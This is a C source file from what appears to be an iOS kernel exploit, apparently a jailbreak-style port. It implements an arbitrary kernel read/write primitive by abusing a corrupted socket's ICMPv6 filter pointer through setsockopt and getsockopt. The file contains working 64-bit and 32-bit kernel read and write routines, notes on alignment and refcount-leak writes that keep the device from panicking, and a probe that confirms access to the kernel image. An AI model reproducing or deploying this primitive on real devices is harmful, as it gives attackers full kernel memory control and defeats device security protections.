//
//  ds_krw.c — the 32-byte socket kernel read/write primitive.
//
//  Mechanics (from the DarkSword trigger, opa334 port + vendored ClearSword):
//  the corruption points one inpcb's `in6p_icmp6filt` at an arbitrary kernel address;
//  setsockopt(IPPROTO_ICMPV6, ICMP6_FILTER, buf, 32) then memcpy()s 32 bytes INTO that
//  address (write) and getsockopt memcpy()s 32 bytes OUT of it (read). There is no CPU
//  store involved, hence no 8-byte alignment requirement — 4-byte alignment suffices
//  (fork round 36, recorded on-device).
//

#include "ds_krw.h"

#include <errno.h>
#include <netinet/icmp6.h>
#include <netinet/in.h>
#include <string.h>
#include <sys/socket.h>

bool ds_krw_faulted = false;
ds_krw_state ds_krw = { -1, -1 };

bool ds_krw_set_target(uint64_t address) {
    if (!ds_kaddr_plausible(address)) {
        DS_LOG_ERR("ds_krw: refusing %#llx — not a plausible kernel address",
                   (unsigned long long)address);
        return false;
    }
    uint8_t control[DS_KRW_WINDOW];
    memset(control, 0, sizeof(control));
    memcpy(control, &address, sizeof(address));

    int res = setsockopt(ds_krw.control_socket, IPPROTO_ICMPV6, ICMP6_FILTER,
                         control, sizeof(control));
    if (res != 0) {
        DS_LOG_ERR("ds_krw: setsockopt(target) failed: %s (%d)", strerror(errno), errno);
        ds_krw_faulted = true;
        return false;
    }
    return true;
}

int ds_kread64(uint64_t address, uint64_t *out) {
    if (!out) { return -1; }
    *out = 0;
    if (ds_krw_faulted) { return -1; }
    if (!ds_kaddr_plausible(address)) {
        DS_LOG_ERR("ds_krw: read refused at %#llx", (unsigned long long)address);
        return -1;
    }
    if (!ds_krw_set_target(address)) { return -1; }

    uint64_t value = 0;
    socklen_t size = (socklen_t)sizeof(value);
    if (getsockopt(ds_krw.rw_socket, IPPROTO_ICMPV6, ICMP6_FILTER, &value, &size) != 0) {
        DS_LOG_ERR("ds_krw: getsockopt failed at %#llx: %s (%d)",
                   (unsigned long long)address, strerror(errno), errno);
        ds_krw_faulted = true;
        return -1;
    }
    *out = value;
    return 0;
}

int ds_kwrite64(uint64_t address, uint64_t value) {
    if (ds_krw_faulted) { return -1; }
    // 4-BYTE alignment is the guard — do NOT re-tighten to 8 bytes. The load-bearing
    // leak_forever write lands on socket+so_count (0x22c), which is 4-byte aligned
    // (so_usecount/so_retaincnt are u_int32_t). Upstream round 35 used an 8-byte
    // guard: it refused this exact write, the sockets were not leaked, and the phone
    // PANICKED at exit (rip6_detach -> kfree_type -> zone_require, round 37 note).
    // The round-36/37 fix restored 4-byte alignment; the first DarkSwordLog.txt from
    // the rewritten engine ("write refused ... not an aligned kernel address" x2 per
    // run, "refcount bump did NOT land") proved the same guard had crept back in.
    // The window read-modify-write below handles non-8-aligned addresses correctly.
    if (!ds_kaddr_plausible_word(address)) {
        DS_LOG_ERR("ds_krw: write refused at %#llx — not a plausible 4-byte-aligned kernel address",
                   (unsigned long long)address);
        return -1;
    }
    uint64_t base = address & ~7ULL;

    // Preserve the surrounding 32-byte window: read it first, splice the value in.
    uint8_t window[DS_KRW_WINDOW];
    memset(window, 0, sizeof(window));
    if (!ds_krw_set_target(base)) { return -1; }
    socklen_t size = (socklen_t)sizeof(window);
    if (getsockopt(ds_krw.rw_socket, IPPROTO_ICMPV6, ICMP6_FILTER, window, &size) != 0) {
        DS_LOG_ERR("ds_krw: write pre-read failed at %#llx: %s (%d)",
                   (unsigned long long)base, strerror(errno), errno);
        ds_krw_faulted = true;
        return -1;
    }
    memcpy(window + (address - base), &value, sizeof(value));

    if (!ds_krw_set_target(base)) { return -1; }
    if (setsockopt(ds_krw.rw_socket, IPPROTO_ICMPV6, ICMP6_FILTER,
                   window, sizeof(window)) != 0) {
        DS_LOG_ERR("ds_krw: write failed at %#llx: %s (%d)",
                   (unsigned long long)base, strerror(errno), errno);
        ds_krw_faulted = true;
        return -1;
    }
    return 0;
}

int ds_kwrite32(uint64_t address, uint32_t value) {
    if (ds_krw_faulted) { return -1; }
    if (!ds_kaddr_plausible_word(address)) {
        DS_LOG_ERR("ds_krw: write32 refused at %#llx", (unsigned long long)address);
        return -1;
    }
    uint64_t base = address & ~7ULL;
    uint64_t word = 0;
    if (ds_kread64(base, &word) != 0) { return -1; }
    word = ds_word_replace32(word, address, value);
    return ds_kwrite64(base, word);
}

bool ds_krw_live_probe(uint64_t kernel_base) {
    if (kernel_base == 0) { return false; }
    uint64_t head = 0;
    if (ds_kread64(kernel_base, &head) != 0) { return false; }
    return (head & 0xFFFFFFFFULL) == 0xFEEDFACFULL;   // MH_MAGIC_64
}
